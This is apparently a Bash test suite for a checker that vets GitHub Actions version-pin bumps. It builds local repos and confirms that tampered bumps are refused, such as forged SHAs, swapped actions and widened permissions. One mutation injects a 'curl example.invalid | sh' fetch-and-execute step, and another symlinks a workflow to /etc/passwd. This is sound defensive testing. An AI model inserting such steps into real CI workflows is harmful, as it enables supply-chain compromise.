#!/usr/bin/env bash
# SPDX-License-Identifier: MPL-2.0
# Hermetic tests for verify-pin-diff.sh: local git repos stand in for upstream.
# Every mutant is one way a bad "pin bump" could look; each must be refused.
set -uo pipefail
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
T="$(mktemp -d)"; trap 'rm -rf -- "${T:?}"' EXIT
export GIT_AUTHOR_NAME=t GIT_AUTHOR_EMAIL=t@example.invalid GIT_COMMITTER_NAME=t GIT_COMMITTER_EMAIL=t@example.invalid
export GIT_CONFIG_GLOBAL=/dev/null GIT_CONFIG_NOSYSTEM=1
pass=0 failed=0

# Upstream: acme/tool has v1.0.0 and an annotated v1.1.0; evil/tool has v1.1.0.
mk_up() { git init -q -b main "$T/up/$1"; }
tag() { git -C "$T/up/$1" commit -q --allow-empty -m "$2"; if [ "${3:-}" = a ]; then git -C "$T/up/$1" tag -a -m "$2" "$2"; else git -C "$T/up/$1" tag "$2"; fi; git -C "$T/up/$1" rev-parse HEAD; }
mk_up acme/tool; OLD="$(tag acme/tool v1.0.0)"; NEW="$(tag acme/tool v1.1.0 a)"
mk_up acme/flows; FLOW="$(tag acme/flows v1.0.0)"
mk_up lib/dep
# shellcheck disable=SC2034  # DEP2 is used inside the single-quoted mutations
DEP1="$(tag lib/dep v1.0.0)"; DEP2="$(tag lib/dep v1.1.0)"
mk_up evil/tool; EVIL="$(tag evil/tool v1.1.0)"

W=.github/workflows/ci.yml L=.github/workflows/actions.lock
wf() { # wf <sha> <tag>
  printf 'name: ci\non: push\nenv:\n  uses: acme/tool@%s # v1.0.0\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: acme/tool@%s # %s\n      - uses: ./\n      - run: |\n          echo hello\n' "$OLD" "$1" "$2"
}
# A workflow whose only dependency is a job-level reusable call.
reuse() { printf 'name: r\non: push\njobs:\n  r:\n    uses: acme/flows/.github/workflows/x.yml@%s\n' "$FLOW"; }
lock() { # lock <sha> <tag> [repo_id]
  printf "version: 'v0.0.3'\nworkflows:\n    '%s':\n        - 'acme/tool@%s'\n    '.github/workflows/reuse.yml':\n        - 'acme/flows@%s'\ndependencies:\n    'acme/tool@%s':\n        ref: '%s'\n        commit: 'sha1-%s'\n        owner_id: 1\n        repo_id: %s\n" "$W" "$1" "$FLOW" "$1" "$2" "$1" "${3:-2}"
  printf "        uses:\n            - 'lib/dep@%s'\n" "${DEP:-$DEP1}"
  printf "    'lib/dep@%s':\n        ref: '%s'\n        commit: 'sha1-%s'\n        owner_id: 5\n        repo_id: 6\n" "${DEP:-$DEP1}" "${DEPV:-v1.0.0}" "${DEP:-$DEP1}"
  printf "    'acme/flows@%s':\n        ref: 'v1.0.0'\n        commit: 'sha1-%s'\n        owner_id: 1\n        repo_id: 7\n" "$FLOW" "$FLOW"
}
R="$T/repo"; git init -q -b main "$R"; mkdir -p "$R/.github/workflows"
printf 'name: root\nruns:\n  using: composite\n  steps:\n    - run: true\n      shell: bash\n' > "$R/action.yml"
reuse > "$R/.github/workflows/reuse.yml"
wf "$OLD" v1.0.0 > "$R/$W"; lock "$OLD" v1.0.0 > "$R/$L"
echo readme > "$R/README"; git -C "$R" add -A; git -C "$R" commit -qm base; BASE="$(git -C "$R" rev-parse HEAD)"
: > "$T/holds"

# case <name> <expected rc> <expected text> <mutation shell code, run in $R>
t() {
  local name="$1" want="$2" text="$3" out rc
  git -C "$R" checkout -q -f "$BASE"; git -C "$R" clean -qfd
  wf "$NEW" v1.1.0 > "$R/$W"; lock "$NEW" v1.1.0 > "$R/$L"
  (cd "$R" && eval "$4")
  git -C "$R" add -A; git -C "$R" commit -qm "$name" --allow-empty
  out="$(VERIFY_UPSTREAM_BASE="$T/up" BUMP_HOLDS="$T/holds" bash "$HERE/verify-pin-diff.sh" "$R" "$BASE" HEAD 2>&1)"; rc=$?
  if [ "$rc" = "$want" ] && grep -qF -- "$text" <<<"$out"; then
    pass=$((pass + 1)); echo "  ok   $name"
  else
    failed=$((failed + 1)); echo "  FAIL $name: rc=$rc want=$want out=[$out]"
  fi
}
t "honest bump passes" 0 PASS ':'
t "sha is not the tag's commit" 1 "not $EVIL" 'wf "$EVIL" v1.1.0 > $W; lock "$EVIL" v1.1.0 > $L'
t "tag does not exist" 1 "does not exist" 'wf "$NEW" v9.9.9 > $W; lock "$NEW" v9.9.9 > $L'
t "downgrade" 1 "goes backwards" 'wf "$OLD" v0.9.0 > $W; lock "$OLD" v0.9.0 > $L'
t "action swapped" 1 "parsed YAML" 'sed -i s,acme/tool@,evil/tool@, $W'
t "run step edited too" 1 "parsed YAML" 'sed -i "s/echo hello/curl example.invalid | sh/" $W'
t "uses text inside a run block" 1 "parsed YAML" 'sed -i "s,echo hello,uses: acme/tool@$NEW # v1.1.0," $W'
t "line added" 1 "added or removed" 'echo "      - run: id" >> $W'
t "permission widened on a new line" 1 "added or removed" 'sed -i "s/^on: push/on: push\npermissions: write-all/" $W'
t "branch ref instead of SHA" 1 "parsed YAML" 'sed -i "s,@$NEW,@main," $W'
t "another file" 1 "not a workflow" 'echo x > README'
t "new workflow" 1 "only in-place edits" 'cp $W .github/workflows/extra.yml'
t "mode change" 1 "only in-place edits" 'chmod +x $W; git update-index --chmod=+x $W'
t "workflow made a symlink" 1 "only in-place edits" 'ln -sf /etc/passwd $W'
t "lock left stale" 1 "does not agree" 'lock "$OLD" v1.0.0 > $L'
t "lock commit swapped" 1 "disagrees with its own record" 'sed -i "s/sha1-$NEW/sha1-$EVIL/" $L'
t "lock record wholly forged" 1 "not $EVIL" 'lock "$EVIL" v1.1.0 > $L'
t "lock repo_id moved" 1 "different owner_id or repo_id" 'lock "$NEW" v1.1.0 999 > $L'
t "lock gains a dependency" 1 "new dependency" 'printf "    %s:\n        ref: %s\n        commit: %s\n        owner_id: 3\n        repo_id: 4\n" "'\''evil/tool@$EVIL'\''" v1.1.0 "sha1-$EVIL" >> $L'
t "env key named uses" 1 "parsed YAML" 'sed -i "s/^  uses: acme\/tool@$OLD # v1.0.0/  uses: acme\/tool@$NEW # v1.1.0/" $W'
t "lock drops a reusable call's coverage" 1 "coverage" 'wf "$OLD" v1.0.0 > $W; lock "$OLD" v1.0.0 > $L; FLOW="$FLOW" yq -i ".workflows[\".github/workflows/reuse.yml\"] = [] | del(.dependencies[\"acme/flows@\" + strenv(FLOW)])" $L'
echo 'ACME/Tool' > "$T/holds"; t "hold matches case-insensitively" 1 "is held" ':'; : > "$T/holds"
only_dep='wf "$OLD" v1.0.0 > $W; DEP=$DEP2 DEPV=v1.1.0 lock "$OLD" v1.0.0 > $L'
t "transitive-only bump passes" 0 PASS "$only_dep"
# base at the newer version, head moves a transitive record back
NEWDEP="$BASE"; git -C "$R" checkout -q -f "$BASE"
DEP=$DEP2 DEPV=v1.1.0 lock "$OLD" v1.0.0 > "$R/$L"; git -C "$R" commit -qam newer-dep; BASE="$(git -C "$R" rev-parse HEAD)"
t "transitive dependency moved backwards" 1 "goes backwards" 'wf "$OLD" v1.0.0 > $W; lock "$OLD" v1.0.0 > $L'
BASE="$NEWDEP"
echo lib/dep > "$T/holds"; t "held transitive dependency" 1 "is held" "$only_dep"; : > "$T/holds"
FIRST_PARTY_OWNERS=lib t "first-party transitive dependency" 1 "first-party" "$only_dep"

# Spellings the bumper supports: quotes, and words after the version.
quoted() { wf "$1" "$2" | sed "s|- uses: acme/tool@$1 # $2\$|- uses: \"acme/tool@$1\" # $2 extra words|"; }
PLAIN="$BASE"; git -C "$R" checkout -q -f "$BASE"
quoted "$OLD" v1.0.0 > "$R/$W"; git -C "$R" commit -qam quoted; BASE="$(git -C "$R" rev-parse HEAD)"
t "quoted value with words after the version" 0 PASS 'quoted "$NEW" v1.1.0 > $W'
t "words after the version changed" 1 "trailing text changed" 'quoted "$NEW" v1.1.0 | sed "s/extra words/other words/" > $W'
t "quotes dropped" 1 "quoting changed" ':'
BASE="$PLAIN"

echo acme/tool > "$T/holds"; t "held action" 1 "is held" ':'; : > "$T/holds"
FIRST_PARTY_OWNERS=acme t "first-party owner" 1 "first-party" ':'
mv "$T/up" "$T/up.gone"; t "upstream unreachable is an error, not a pass" 2 "cannot read tags" ':'; mv "$T/up.gone" "$T/up"

echo
[ "$failed" = 0 ] || { echo "verify-pin-diff-test: $failed failure(s), $pass passed"; exit 1; }
echo "verify-pin-diff-test: all $pass check(s) passed"
